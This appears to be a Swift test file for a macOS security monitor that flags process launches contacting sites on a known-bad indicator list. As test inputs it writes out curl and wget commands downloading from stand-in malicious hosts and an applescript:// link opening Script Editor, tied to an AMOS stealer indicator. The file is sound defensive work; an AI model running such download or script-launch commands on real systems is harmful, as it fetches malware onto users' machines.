import Foundation
import Testing

@testable import MacxCore

/// The live watch's exec rule against the bad-site list (fixture list: badSites() in BadSiteLookupTests.swift).
@Suite("Bad sites in the live watch")
struct BadSiteWatchTests {
    let rules = WatchRules(
        home: URL(fileURLWithPath: "/Users/v"), signatures: FakeSignatures(byPath: [:]), indicators: IndicatorFeedSource(fixed: badSites()))

    func alerts(_ tool: String, _ args: [String]) -> [WatchAlert] {
        let argJSON = String(data: try! JSONSerialization.data(withJSONObject: args), encoding: .utf8)!
        let line = event(
            "exec", process: proc("/bin/zsh", platform: true), body: #"{"target":\#(proc(tool, platform: true)),"args":\#(argJSON)}"#)
        return rules.evaluate(ESEvent.parse(line)!)
    }

    @Test func aDownloaderFetchingFromAListedSite() {
        let a = alerts("/usr/bin/curl", ["curl", "-o", "/tmp/x", "https://cdn.bad.example/a"])
        let hit = a.first { $0.rule == "known-bad-site" }
        #expect(hit?.severity == .critical)
        #expect((hit?.detail ?? "").contains("AMOS"))
        #expect(
            alerts("/usr/bin/open", ["open", "https://get.community.example/"]).first { $0.rule == "known-bad-site" }?.severity == .medium)
    }

    @Test func aLinkInSomeOtherProgramsTextIsNotAVisit() {
        #expect(alerts("/usr/bin/git", ["git", "commit", "-m", "block https://bad.example"]).isEmpty)
    }

    @Test func openingScriptEditorWithAScript() {
        let a = alerts("/usr/bin/open", ["open", "applescript://com.apple.scripteditor?action=new&script=beep"])
        #expect(a.contains { $0.rule == "opens-script-editor" && $0.severity == .high })
    }
}

@Suite("Bad sites in the live watch: text inside a shell")
struct BadSiteWatchShellTests {
    let rules = WatchRules(
        home: URL(fileURLWithPath: "/Users/v"), signatures: FakeSignatures(byPath: [:]), indicators: IndicatorFeedSource(fixed: badSites()))

    func alerts(_ code: String) -> [WatchAlert] {
        let argJSON = String(data: try! JSONSerialization.data(withJSONObject: ["zsh", "-c", code]), encoding: .utf8)!
        let line = event(
            "exec", process: proc("/bin/zsh", platform: true), body: #"{"target":\#(proc("/bin/zsh", platform: true)),"args":\#(argJSON)}"#)
        return rules.evaluate(ESEvent.parse(line)!)
    }

    @Test func aLinkQuotedInAShellCommandIsNotAVisit() {
        #expect(!alerts("git commit -m 'IOC: https://bad.example/x'").contains { $0.rule == "known-bad-site" })
        #expect(!alerts("grep -r https://bad.example/ notes/").contains { $0.rule == "known-bad-site" })
    }

    @Test func aShellRunningADownloaderOnIt() {
        #expect(
            alerts("cd /tmp && wget https://cdn.bad.example/tool.zip").contains { $0.rule == "known-bad-site" && $0.severity == .critical })
    }
}
